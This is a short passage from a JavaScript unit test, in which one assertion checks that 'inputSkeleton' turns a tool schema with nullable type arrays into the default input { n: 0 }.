  assert.deepEqual(inputSkeleton({ name: "x", input_schema: { type: ["object", "null"], properties: { n: { type: ["null", "integer"] } } } }), { n: 0 });
});
